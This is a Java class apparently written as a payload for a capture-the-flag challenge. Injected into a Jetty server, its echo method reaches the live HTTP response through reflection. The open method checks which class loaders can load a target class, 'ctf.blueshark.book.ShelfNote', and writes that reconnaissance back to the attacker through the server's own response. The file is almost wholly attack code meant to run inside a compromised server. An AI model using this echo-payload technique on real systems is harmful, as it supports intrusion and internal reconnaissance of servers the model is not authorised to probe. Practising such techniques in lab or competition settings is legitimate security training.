import java.nio.charset.StandardCharsets;

public class EnumProbe2 {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes(StandardCharsets.UTF_8));
    out.getClass().getMethod("flush").invoke(out);
  }
  static String probe(ClassLoader cl, String n) {
    if (cl == null) return "null-loader";
    try { cl.loadClass(n); return "YES"; }
    catch (Throwable t) { return "NO:" + t.getClass().getSimpleName(); }
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder("ENUM2-BEGIN\n");
    String n = "ctf.blueshark.book.ShelfNote";
    ClassLoader sys = ClassLoader.getSystemClassLoader();
    ClassLoader ctx = Thread.currentThread().getContextClassLoader();
    ClassLoader own = EnumProbe2.class.getClassLoader();
    sb.append("sys=").append(sys).append("\n");
    sb.append("ctx=").append(ctx).append("\n");
    sb.append("own=").append(own).append("\n");
    sb.append("sys.loadClass   ").append(probe(sys, n)).append("\n");
    sb.append("ctx.loadClass   ").append(probe(ctx, n)).append("\n");
    sb.append("own.loadClass   ").append(probe(own, n)).append("\n");
    sb.append("Class.forName   ").append(probe(own, n)).append("\n");
    sb.append("codeSource-sys  ").append(String.valueOf(sys.getClass())).append("\n");
    sb.append("ENUM2-END\n");
    echo(sb.toString());
  }
}
